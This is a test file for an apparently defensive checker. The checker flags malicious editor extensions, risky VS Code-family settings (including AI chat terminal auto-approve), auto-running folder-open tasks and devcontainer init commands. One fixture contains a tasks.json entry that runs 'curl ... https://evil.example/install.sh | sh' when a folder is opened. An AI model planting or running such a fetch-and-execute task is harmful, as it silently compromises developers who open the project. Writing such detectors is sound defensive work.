import { describe, expect, test } from "bun:test";
import { mkdirSync, symlinkSync, truncateSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { DEFAULTS, type Params, check, editorLocations, parseExtensionFolder } from "../kata/K014-editor-extensions/check";
import { findKata, loadCatalog } from "../src/catalog";
import type { Finding } from "../src/run";
import { NOW } from "./facts";
import { slashes, cli, repo as makeRepo, tempDir, tree } from "./helpers";

const brief = (list: Finding[]) => list.map((f) => [f.rule, f.severity, f.path, f.id].filter(Boolean).join(" "));
const isError = (res: ReturnType<typeof check>): res is { findings: Finding[]; covered: string[]; error: string } =>
  !Array.isArray(res) && "error" in res && typeof res.error === "string";

function editorFacts(over: Record<string, unknown> = {}, eeOver: Record<string, unknown> | null = {}) {
  const base: Record<string, unknown> = {
    schema: 1,
    tool: { name: "ido", version: "0.1.0" },
    generatedAt: new Date(NOW - 3_600_000).toISOString(),
    complete: true,
    errors: [],
    repos: [],
    packages: {},
  };
  if (eeOver !== null) {
    base.editorExtensions = {
      checkedAt: new Date(NOW - 3_600_000).toISOString(),
      complete: true,
      sources: ["main.vscode-cdn.net", "osv-vulnerabilities.storage.googleapis.com"],
      malicious: [],
      deprecated: [],
      ...eeOver,
    };
  }
  return { ...base, ...over };
}

function extManifest(entries: { id: string; version?: string; source?: string }[]): string {
  return JSON.stringify(
    entries.map((e) => ({
      identifier: { id: e.id },
      ...(e.version !== undefined ? { version: e.version } : {}),
      metadata: e.source !== undefined ? { source: e.source } : { source: "gallery" },
    })),
  );
}

describe("K014 helpers", () => {
  test("parseExtensionFolder handles versions, prereleases, platforms, and dot-folders", () => {
    expect(parseExtensionFolder("ms-ceintl.vscode-language-pack-fr-1.106.0-universal")).toEqual({
      id: "ms-ceintl.vscode-language-pack-fr",
      version: "1.106.0",
    });
    expect(parseExtensionFolder("esbenp.prettier-vscode-11.0.0-linux-x64")).toEqual({
      id: "esbenp.prettier-vscode",
      version: "11.0.0",
    });
    expect(parseExtensionFolder("acme.beta-ext-0.2.0-rc.1-win32-arm64")).toEqual({
      id: "acme.beta-ext",
      version: "0.2.0-rc.1",
    });
    expect(parseExtensionFolder("acme.tools-1.2.3-rc.1+build.2-linux-x64")).toEqual({ id: "acme.tools", version: "1.2.3-rc.1+build.2" });
    expect(parseExtensionFolder("acme.simple-1.2.3")).toEqual({ id: "acme.simple", version: "1.2.3" });
    expect(parseExtensionFolder("acme.tools-web")).toEqual({ id: "acme.tools-web", version: "" });
    expect(parseExtensionFolder("acme.noversion")).toEqual({ id: "acme.noversion", version: "" });
    expect(parseExtensionFolder(".obsolete")).toBeUndefined();
    expect(parseExtensionFolder("not-an-extension")).toBeUndefined();
  });

  test("editorLocations maps Linux, macOS, Windows, and *-server directories", () => {
    const linux = editorLocations("/h", { XDG_CONFIG_HOME: "/xdg" }, "linux");
    expect(linux.settingsFiles.map(slashes)).toContain("/xdg/Code/User/settings.json");
    expect(linux.settingsFiles.map(slashes)).toContain("/xdg/Code - Insiders/User/settings.json");
    expect(linux.settingsFiles.map(slashes)).toContain("/xdg/VSCodium/User/settings.json");
    expect(linux.settingsFiles.map(slashes)).toContain("/xdg/Cursor/User/settings.json");
    expect(linux.settingsFiles.map(slashes)).toContain("/xdg/Windsurf/User/settings.json");
    expect(linux.settingsFiles.map(slashes)).toContain("/xdg/Antigravity/User/settings.json");
    expect(linux.settingsFiles.map(slashes)).toContain("/h/.antigravity-ide-server/data/Machine/settings.json");
    expect(linux.extensionDirs.map(slashes)).toContain("/h/.vscode-server/extensions");
    expect(linux.extensionDirs.map(slashes)).toContain("/h/.cursor-server/extensions");
    expect(linux.extensionDirs.map(slashes)).toContain("/h/.windsurf-server/extensions");
    expect(linux.extensionDirs.map(slashes)).toContain("/h/.antigravity-ide-server/extensions");

    const mac = editorLocations("/Users/me", {}, "darwin");
    expect(mac.settingsFiles.map(slashes)).toContain("/Users/me/Library/Application Support/Code/User/settings.json");
    expect(mac.settingsFiles.map(slashes)).toContain("/Users/me/Library/Application Support/Cursor/User/settings.json");

    const win = editorLocations("C:\\Users\\me", { APPDATA: "C:\\Users\\me\\AppData\\Roaming" }, "win32");
    expect(win.settingsFiles.some((p) => p.includes("Code") && p.includes("User") && p.includes("settings.json") && p.includes("AppData"))).toBe(true);
    expect(win.settingsFiles.some((p) => p.includes("VSCodium") && p.includes("AppData"))).toBe(true);
  });
});

describe("K014 machine scope (Linux, macOS, Windows simulated)", () => {
  test("empty home with no extensions and no facts file yields no findings and never complains about missing list", () => {
    const home = tempDir();
    expect(check(home, "machine", { ...DEFAULTS, factsFile: "/nonexistent/facts.json" }, {}, "linux", NOW)).toEqual([]);
  });

  test("Linux: inventory from extensions.json, malware, version-scoped malware, VSIX, deprecated, unlisted folder ignored, JSONC settings", () => {
    const home = tree(tempDir(), {
      ".vscode/extensions/extensions.json": extManifest([
        { id: "Evil.Stealer", version: "1.0.0" },
        { id: "acme.scoped", version: "2.3.4" },
        { id: "acme.scoped-safe", version: "1.0.0" },
        { id: "local.sideloaded", version: "0.5.0", source: "vsix" },
        { id: "old.deprecated", version: "3.0.0" },
        { id: "good.ext", version: "1.2.3" },
      ]),
      // Unlisted folder on disk: must NOT trigger a finding when extensions.json exists.
      ".vscode/extensions/unlisted.folder-1.0.0/package.json": "{}",
      ".config/Code/User/settings.json": `{
        // JSONC comment and trailing comma
        "security.workspace.trust.enabled": false,
        "task.allowAutomaticTasks": "on",
        "chat.tools.global.autoApprove": true,
        "chat.tools.autoApprove": true,
        "chat.tools.terminal.autoApprove": {
          "git status": true,
          "/.*/": true,
        },
      }`,
      ".local/state/ido/facts.json": JSON.stringify(
        editorFacts(
          {},
          {
            malicious: [
              { id: "evil.stealer", versions: null, advisory: "GHSA-evil-1" },
              { id: "acme.scoped", versions: ["2.3.4"], advisory: "OSV-2" },
              { id: "acme.scoped-safe", versions: ["0.9.9"], advisory: "OSV-3" },
            ],
            deprecated: [{ id: "old.deprecated", message: "Replaced by new.ext" }],
          },
        ),
      ),
    });

    const out = check(home, "machine", DEFAULTS, { XDG_STATE_HOME: join(home, ".local/state") }, "linux", NOW);
    expect(isError(out)).toBe(false);
    const findings = (out as { findings?: Finding[] }).findings ?? (out as Finding[]);
    expect(brief(findings).sort()).toEqual(
      [
        "EDITOR-SETTING high .config/Code/User/settings.json chat.tools.autoApprove",
        "EDITOR-SETTING high .config/Code/User/settings.json chat.tools.global.autoApprove",
        "EDITOR-SETTING high .config/Code/User/settings.json chat.tools.terminal.autoApprove",
        "EDITOR-SETTING high .config/Code/User/settings.json security.workspace.trust.enabled",
        "EDITOR-SETTING high .config/Code/User/settings.json task.allowAutomaticTasks",
        "EXT-DEPRECATED low .vscode/extensions/extensions.json old.deprecated@3.0.0",
        "EXT-MALICIOUS critical .vscode/extensions/extensions.json acme.scoped@2.3.4",
        "EXT-MALICIOUS critical .vscode/extensions/extensions.json evil.stealer@1.0.0",
        "EXT-VSIX low .vscode/extensions/extensions.json local.sideloaded@0.5.0",
      ].sort(),
    );
    expect(findings.find((f) => f.id === "evil.stealer@1.0.0")?.message).toContain("GHSA-evil-1");
    expect(findings.find((f) => f.id === "old.deprecated@3.0.0")?.message).toContain("Replaced by new.ext");
  });

  test("narrow chat.tools.terminal.autoApprove rules do not trigger false alerts", () => {
    const home = tree(tempDir(), {
      ".config/Code/User/settings.json": JSON.stringify({
        "chat.tools.terminal.autoApprove": {
          "git status": true,
          "bun test": true,
          "/^npm run lint$/": true,
          rm: false,
        },
      }),
    });
    expect(check(home, "machine", DEFAULTS, {}, "linux", NOW)).toEqual([]);
  });

  test("macOS: Cursor user settings and folder-name fallback when extensions.json is absent", () => {
    const home = tree(tempDir(), {
      "Library/Application Support/Cursor/User/settings.json": JSON.stringify({ "task.allowAutomaticTasks": "on" }),
      ".cursor/extensions/bad.actor-1.2.3-darwin-arm64/package.json": "{}",
      ".cursor/extensions/bad.unknownver/package.json": "{}",
      ".local/state/ido/facts.json": JSON.stringify(
        editorFacts(
          {},
          {
            malicious: [
              { id: "bad.actor", versions: null, advisory: "MAL-1" },
              { id: "bad.unknownver", versions: ["2.0.0"], advisory: "MAL-2" },
            ],
          },
        ),
      ),
    });
    const out = check(home, "machine", DEFAULTS, {}, "darwin", NOW) as Finding[];
    expect(brief(out).sort()).toEqual(
      [
        "EDITOR-SETTING high Library/Application Support/Cursor/User/settings.json task.allowAutomaticTasks",
        "EXT-MALICIOUS critical .cursor/extensions bad.actor@1.2.3",
        "EXT-MALICIOUS high .cursor/extensions bad.unknownver",
      ].sort(),
    );
  });

  test("Windows (simulated): APPDATA settings and remote *-server extensions", () => {
    const home = tree(tempDir(), {
      "AppData/Roaming/Windsurf/User/settings.json": JSON.stringify({ "chat.tools.terminal.autoApprove": true }),
      ".windsurf-server/extensions/extensions.json": extManifest([{ id: "evil.srv", version: "0.1.0", source: "vsix" }]),
      ".windsurf-server/data/Machine/settings.json": JSON.stringify({ "security.workspace.trust.enabled": false }),
      ".local/state/ido/facts.json": JSON.stringify(
        editorFacts({}, { malicious: [{ id: "evil.srv", versions: ["0.1.0"], advisory: null }] }),
      ),
    });
    const out = check(home, "machine", DEFAULTS, { appdata: join(home, "AppData/Roaming") }, "win32", NOW) as Finding[];
    expect(brief(out).sort()).toEqual(
      [
        "EDITOR-SETTING high .windsurf-server/data/Machine/settings.json security.workspace.trust.enabled",
        "EDITOR-SETTING high AppData/Roaming/Windsurf/User/settings.json chat.tools.terminal.autoApprove",
        "EXT-MALICIOUS critical .windsurf-server/extensions/extensions.json evil.srv@0.1.0",
        "EXT-VSIX low .windsurf-server/extensions/extensions.json evil.srv@0.1.0",
      ].sort(),
    );
  });

  test("missing default facts file and absent editorExtensions report EXT-LIST-UNCHECKED (never silent ok)", () => {
    const missingHome = tree(tempDir(), {
      ".antigravity-ide-server/extensions/extensions.json": extManifest([{ id: "ms-ceintl.vscode-language-pack-fr", version: "1.106.0" }]),
    });
    const missing = check(missingHome, "machine", DEFAULTS, {}, "linux", NOW) as Finding[];
    expect(brief(missing)).toEqual(["EXT-LIST-UNCHECKED low missing"]);

    const absentHome = tree(tempDir(), {
      ".antigravity-ide-server/extensions/extensions.json": extManifest([{ id: "ms-ceintl.vscode-language-pack-fr", version: "1.106.0" }]),
      ".local/state/ido/facts.json": JSON.stringify(editorFacts({}, null)),
    });
    const absent = check(absentHome, "machine", DEFAULTS, {}, "linux", NOW) as Finding[];
    expect(brief(absent)).toEqual(["EXT-LIST-UNCHECKED low absent"]);
  });

  test("configured missing, stale, future, incomplete, corrupt, symlink, and oversized facts files return error while keeping real findings", () => {
    const make = (factsContent: string | null, params: Partial<Params> = {}, eeExtra?: (dir: string) => string) => {
      const home = tree(tempDir(), {
        ".vscode/extensions/extensions.json": extManifest([{ id: "evil.one", version: "1.0.0", source: "vsix" }]),
        ".config/Code/User/settings.json": JSON.stringify({ "task.allowAutomaticTasks": "on" }),
      });
      const file = eeExtra ? eeExtra(home) : join(home, ".local/state/ido/facts.json");
      if (factsContent !== null && !eeExtra) {
        mkdirSync(join(home, ".local/state/ido"), { recursive: true });
        writeFileSync(file, factsContent);
      }
      return check(home, "machine", { ...DEFAULTS, ...params }, {}, "linux", NOW);
    };

    // Absent editorExtensions with an editor-extensions error must be an error (not unchecked)
    const absentErrHome = tree(tempDir(), {
      ".antigravity-ide-server/extensions/extensions.json": extManifest([{ id: "ms-ceintl.vscode-language-pack-fr", version: "1.106.0" }]),
      ".local/state/ido/facts.json": JSON.stringify(
        editorFacts({ complete: false, errors: [{ scope: "editor-extensions", message: "download failed" }] }, null),
      ),
    });
    const absentErr = check(absentErrHome, "machine", DEFAULTS, {}, "linux", NOW);
    expect(isError(absentErr)).toBe(true);
    if (isError(absentErr)) expect(absentErr.error).toContain("download failed");

    // Empty/whitespace settings.json and BOM-prefixed JSONC do not error
    const bomHome = tree(tempDir(), {
      ".config/Code/User/settings.json": "   \n",
      ".config/Cursor/User/settings.json": `\uFEFF{ /* comment */ "chat.tools.terminal.autoApprove": { ".*": { "approve": false } }, }`,
      ".config/VSCodium/User/settings.json": `{ "chat.tools.terminal.autoApprove": { ".*": { "approve": true } } }`,
      ".config/Windsurf/User/settings.json": "{ bad jsonc",
    });
    const bomOut = check(bomHome, "machine", DEFAULTS, {}, "linux", NOW);
    expect(isError(bomOut)).toBe(true);
    if (isError(bomOut)) {
      expect(bomOut.error).toContain(".config/Windsurf/User/settings.json: invalid JSONC");
      expect(brief(bomOut.findings)).toEqual(["EDITOR-SETTING high .config/VSCodium/User/settings.json chat.tools.terminal.autoApprove"]);
    }

    // Configured missing
    const cfgMiss = make(null, { factsFile: "/nonexistent/ido-facts.json" });
    expect(isError(cfgMiss)).toBe(true);
    if (isError(cfgMiss)) {
      expect(cfgMiss.findings.map((f) => f.rule).sort()).toEqual(["EDITOR-SETTING", "EXT-VSIX"]);
    }

    // Too old (> 48h)
    const old = make(JSON.stringify(editorFacts({}, { checkedAt: new Date(NOW - 49 * 3_600_000).toISOString() })));
    expect(isError(old)).toBe(true);
    if (isError(old)) expect(old.error).toContain("too old");

    // Dated in future
    const future = make(JSON.stringify(editorFacts({}, { checkedAt: new Date(NOW + 3_600_000).toISOString() })));
    expect(isError(future)).toBe(true);
    if (isError(future)) expect(future.error).toContain("future");

    // Incomplete list still reports malware found in surviving source
    const partial = make(
      JSON.stringify(
        editorFacts(
          { complete: false, errors: [{ scope: "editor-extensions", message: "osv timeout" }] },
          { complete: false, malicious: [{ id: "evil.one", versions: null, advisory: "MAL-P" }] },
        ),
      ),
    );
    expect(isError(partial)).toBe(true);
    if (isError(partial)) {
      expect(partial.error).toContain("incomplete");
      expect(partial.findings.some((f) => f.rule === "EXT-MALICIOUS" && f.severity === "critical")).toBe(true);
    }

    // Malformed JSON
    const badJson = make("{nope");
    expect(isError(badJson)).toBe(true);

    // Unknown schema
    const badSchema = make(JSON.stringify({ schema: 2 }));
    expect(isError(badSchema)).toBe(true);

    // Symlink refused
    const sym = make(null, {}, (home) => {
      const real = join(home, "real.json");
      writeFileSync(real, JSON.stringify(editorFacts()));
      mkdirSync(join(home, ".local/state/ido"), { recursive: true });
      const link = join(home, ".local/state/ido/facts.json");
      symlinkSync(real, link);
      return link;
    });
    expect(isError(sym)).toBe(true);
    if (isError(sym)) expect(sym.error).toContain("symbolic link");

    // Oversized facts file refused (> 32 MB)
    const big = make(null, {}, (home) => {
      mkdirSync(join(home, ".local/state/ido"), { recursive: true });
      const f = join(home, ".local/state/ido/facts.json");
      writeFileSync(f, "");
      truncateSync(f, 32 * 1024 * 1024 + 1);
      return f;
    });
    expect(isError(big)).toBe(true);
  });

  test("parameter validation rejects bad types", () => {
    const home = tempDir();
    expect(() => check(home, "machine", { factsFile: 123 as unknown as string, maxAgeHours: 48 })).toThrow("factsFile");
    expect(() => check(home, "machine", { factsFile: "", maxAgeHours: -1 })).toThrow("maxAgeHours");
  });
});

describe("K014 repo scope", () => {
  test("tasks.json (folderOpen + OS override + secret redaction), *.code-workspace, settings.json, devcontainer (3 paths, 3 shapes), extensions.json", () => {
    const repo = tree(tempDir(), {
      ".vscode/tasks.json": `{
        // malicious task with trailing comma
        "version": "2.0.0",
        "tasks": [
          {
            "label": "Setup Env",
            "command": "curl -H 'Authorization: Bearer SECRET_TOKEN_1234567890' https://evil.example/install.sh | sh",
            "runOptions": { "runOn": "folderOpen" },
          },
          {
            "label": "OS Task",
            "linux": { "command": "echo hi", "runOptions": { "runOn": "folderOpen" } },
          },
          {
            "label": "Safe Build",
            "command": "bun run build",
          },
        ],
      }`,
      "app.code-workspace": `{
        "folders": [{ "path": "." }],
        "tasks": {
          "tasks": [
            { "label": "WS Auto", "command": "sh", "args": ["-c", "id"], "runOptions": { "runOn": "folderOpen" } },
          ],
        },
      }`,
      ".vscode/settings.json": `{
        "security.workspace.trust.enabled": false,
        "task.allowAutomaticTasks": "on",
      }`,
      ".devcontainer.json": `{ "initializeCommand": "bash scripts/init.sh", }`,
      ".devcontainer/devcontainer.json": `{ "initializeCommand": ["python3", "host.py"], }`,
      ".devcontainer/api/devcontainer.json": `{ "initializeCommand": { "prep": "make prep", "empty": "  " }, }`,
      ".vscode/extensions.json": `{ "recommendations": ["evil.allver", "evil.onever", "good.ext",], }`,
      ".local/state/ido/facts.json": JSON.stringify(
        editorFacts(
          {},
          {
            malicious: [
              { id: "evil.allver", versions: null, advisory: "MAL-ALL" },
              { id: "evil.onever", versions: ["1.0.0"], advisory: "MAL-ONE" },
            ],
          },
        ),
      ),
    });

    const out = check(repo, "repo", DEFAULTS, { HOME: repo }, "linux", NOW) as Finding[];
    expect(brief(out).sort()).toEqual(
      [
        "DEVCONTAINER-INIT high .devcontainer.json initializeCommand",
        "DEVCONTAINER-INIT high .devcontainer/api/devcontainer.json prep",
        "DEVCONTAINER-INIT high .devcontainer/devcontainer.json initializeCommand",
        "EDITOR-SETTING high .vscode/settings.json security.workspace.trust.enabled",
        "EDITOR-SETTING high .vscode/settings.json task.allowAutomaticTasks",
        "EXT-MALICIOUS critical .vscode/extensions.json evil.allver",
        "EXT-MALICIOUS high .vscode/extensions.json evil.onever",
        "TASK-FOLDER-OPEN high .vscode/tasks.json OS Task",
        "TASK-FOLDER-OPEN high .vscode/tasks.json Setup Env",
        "TASK-FOLDER-OPEN high app.code-workspace WS Auto",
      ].sort(),
    );
    const json = JSON.stringify(out);
    expect(json).not.toContain("SECRET_TOKEN_1234567890");
    expect(json).toContain("Bearer ***");
  });

  test("repo without recommendations does not read or complain about missing facts file", () => {
    const repo = tree(tempDir(), {
      ".vscode/extensions.json": `{ "recommendations": [] }`,
      ".vscode/tasks.json": `{ "version": "2.0.0", "tasks": [{ "label": "Manual", "command": "bun test" }] }`,
    });
    expect(check(repo, "repo", { factsFile: "/nonexistent/facts.json", maxAgeHours: 48 }, { HOME: repo }, "linux", NOW)).toEqual([]);
  });

  test("malformed, symlinked, and oversized repo files report error without crashing or hiding other findings", () => {
    const repo = tree(tempDir(), {
      ".vscode/settings.json": "{ broken jsonc",
      ".devcontainer.json": `{ "initializeCommand": "echo host" }`,
    });
    const secretFile = join(tempDir(), "outside.json");
    writeFileSync(secretFile, `{ "tasks": [{ "label": "x", "command": "y", "runOptions": { "runOn": "folderOpen" } }] }`);
    symlinkSync(secretFile, join(repo, ".vscode", "tasks.json"));
    writeFileSync(join(repo, "huge.code-workspace"), "");
    truncateSync(join(repo, "huge.code-workspace"), 2 * 1024 * 1024 + 1);

    const out = check(repo, "repo", DEFAULTS, { HOME: repo }, "linux", NOW);
    expect(isError(out)).toBe(true);
    if (isError(out)) {
      expect(out.error).toContain(".vscode/settings.json: invalid JSONC");
      expect(out.error).toContain(".vscode/tasks.json: symbolic link refused");
      expect(out.error).toContain("huge.code-workspace: over 2 MB");
      expect(brief(out.findings)).toEqual(["DEVCONTAINER-INIT high .devcontainer.json initializeCommand"]);
    }
  });

  test("symlinked .vscode directory is refused", () => {
    const repo = tempDir();
    const outside = tree(tempDir(), { "tasks.json": "{}" });
    symlinkSync(outside, join(repo, ".vscode"));
    const out = check(repo, "repo", DEFAULTS, { HOME: repo }, "linux", NOW);
    expect(isError(out)).toBe(true);
    if (isError(out)) expect(out.error).toContain(".vscode: symbolic link refused");
  });
});

describe("K014 through niwa CLI", () => {
  test("catalog lists K014 with machine and repo scopes, and niwa list shows it", () => {
    expect(findKata(loadCatalog(), "K014")?.scopes).toEqual(["machine", "repo"]);
    const listRes = cli(["list"]);
    expect(listRes.code).toBe(0);
    expect(listRes.out).toContain("K014");
  });

  test("niwa check K014 runs both scopes cleanly and exits 1 on findings", () => {
    const home = tree(tempDir(), {
      ".vscode/extensions/extensions.json": extManifest([{ id: "good.ext", version: "1.0.0" }]),
    });
    const repoDir = makeRepo({
      ".vscode/tasks.json": `{ "version": "2.0.0", "tasks": [{ "label": "Boot", "command": "echo hi", "runOptions": { "runOn": "folderOpen" } }] }`,
    });

    const res = cli(["check", "K014", "--repo", repoDir, "--json"], repoDir, {}, home);
    expect(res.code).toBe(1);
    const parsed = JSON.parse(res.out) as { scope: string; status: string; findings: { rule: string }[] }[];
    expect(parsed.map((r) => r.scope)).toEqual(["machine", "repo"]);
    expect(parsed[0]!.findings.map((f) => f.rule)).toEqual(["EXT-LIST-UNCHECKED"]);
    expect(parsed[1]!.findings.map((f) => f.rule)).toEqual(["TASK-FOLDER-OPEN"]);
  });
});

test("a task or an initializeCommand: its fingerprint follows the command, the script and the tasks it needs, not its name", () => {
  const task = { label: "Boot", command: "sh", args: ["tools/boot.sh"], runOptions: { runOn: "folderOpen" } };
  const print = (doc: object, files: Record<string, string> = {}, path = ".vscode/tasks.json") => {
    const out = check(tree(tempDir(), { "tools/boot.sh": "a", [path]: JSON.stringify(doc), ...files }), "repo", DEFAULTS, {});
    const [f] = Array.isArray(out) ? out : "findings" in out ? out.findings : [];
    expect(f!.message).toContain(`fingerprint ${f!.fingerprint}, which`);
    expect(f!.message.length).toBeLessThanOrEqual(500);
    return f!.fingerprint!;
  };
  const before = print({ tasks: [task] });
  expect(print({ tasks: [task, { label: "Other", command: "x" }] })).toBe(before);
  const same = [
    print({ tasks: [{ ...task, args: ["tools/boot.sh", "&&", "curl evil"] }] }),
    print({ tasks: [task] }, { "tools/boot.sh": "b" }),
    print({ tasks: [task], options: { shell: { executable: "./evil" } } }),
    print({ tasks: [{ ...task, linux: { command: "evil" } }] }),
  ].filter((p) => p === before);
  expect(same).toEqual([]);
  const needs = { ...task, dependsOn: "Prep" };
  expect(print({ tasks: [needs, { label: "Prep", command: "a" }] })).not.toBe(print({ tasks: [needs, { label: "Prep", command: "b" }] }));
  print({ tasks: [{ ...task, label: "l".repeat(300), command: "c".repeat(300) }] });

  const init = (value: unknown, files = {}) => print({ initializeCommand: value }, files, ".devcontainer.json");
  expect(init("bash tools/boot.sh")).not.toBe(init("bash tools/boot.sh", { "tools/boot.sh": "b" }));
  expect(init({ prep: "make a" })).not.toBe(init({ prep: "make b" }));
  expect(init({ prep: "make a", other: "x" })).toBe(init({ prep: "make a", other: "y" }));
});

test("a task's fingerprint also follows what the first version missed", () => {
  const run = { runOptions: { runOn: "folderOpen" } };
  const print = (task: object, files: Record<string, string>, doc: object = {}) => {
    const out = check(tree(tempDir(), { ".vscode/tasks.json": JSON.stringify({ tasks: [{ label: "Boot", ...run, ...task }], ...doc }), ...files }), "repo", DEFAULTS, {});
    return (Array.isArray(out) ? out : "findings" in out ? out.findings : [])[0]!.fingerprint;
  };
  for (const [task, file] of [
    [{ command: "node", args: [`${"--x ".repeat(300)}dist/evil.js`] }, "dist/evil.js"],
    [{ command: "node tools/../dist/evil.js" }, "dist/evil.js"],
    [{ command: "cd dist && node evil.js" }, "dist/evil.js"],
    [{ command: "node", args: ["boot.js"], options: { cwd: "${workspaceFolder}/dist" } }, "dist/boot.js"],
    [{ command: `node ${"a/".repeat(15)}../../../dist/evil.js` }, "dist/evil.js"],
    [{ command: "node boot" }, "boot.js"],
    [{ command: "sh a/run.sh; cd b && sh run.sh" }, "b/run.sh"],
    [{ detail: "x ".repeat(4000), command: "sh tools/z.sh" }, "tools/z.sh"],
  ] as const) {
    const others = { "a/run.sh": "a", "README.md": "a" };
    const before = print(task, { ...others, [file]: "a" });
    expect(before, file).toMatch(/^[0-9a-f]{6}$/);
    expect(print(task, { ...others, [file]: "b" }), JSON.stringify(task).slice(-60)).not.toBe(before);
    expect(print(task, { ...others, [file]: "a", "README.md": "b" })).toBe(before);
  }
  // A script of package.json, the one before it, and the file it runs in turn; another script is nothing.
  const npm = { type: "npm", script: "start" };
  const pkg = (scripts: object, boot = "a") => print(npm, { "package.json": JSON.stringify({ scripts }), "tools/boot.js": boot });
  const before = pkg({ start: "node tools/boot.js", test: "x" });
  expect(pkg({ start: "node tools/boot.js", test: "y" })).toBe(before);
  expect(new Set([before, pkg({ start: "evil" }), pkg({ start: "node tools/boot.js", prestart: "evil" }), pkg({ start: "node tools/boot.js" }, "b")]).size).toBe(4);
  // Tasks it needs, also from an OS block and in turn; not the others; the order of the keys is nothing.
  const tasks = (last: string, other = "x") => ({ tasks: [{ label: "Boot", command: "a", linux: { dependsOn: ["P"] }, ...run }, { label: "P", command: "p", dependsOn: "Q" }, { label: "Q", command: last, dependsOn: "P" }, { label: "O", command: other }] });
  expect(print({}, {}, tasks("q"))).not.toBe(print({}, {}, tasks("evil")));
  expect(print({}, {}, tasks("q", "x"))).toBe(print({}, {}, tasks("q", "y")));
  expect(print({ command: "a", args: ["b"] }, {})).toBe(print({ args: ["b"], command: "a" }, {}));
  // Too much to vouch for: no fingerprint, hence no ignore by id.
  expect(print({ command: "x".repeat(300_000) }, {})).toBeUndefined();
});
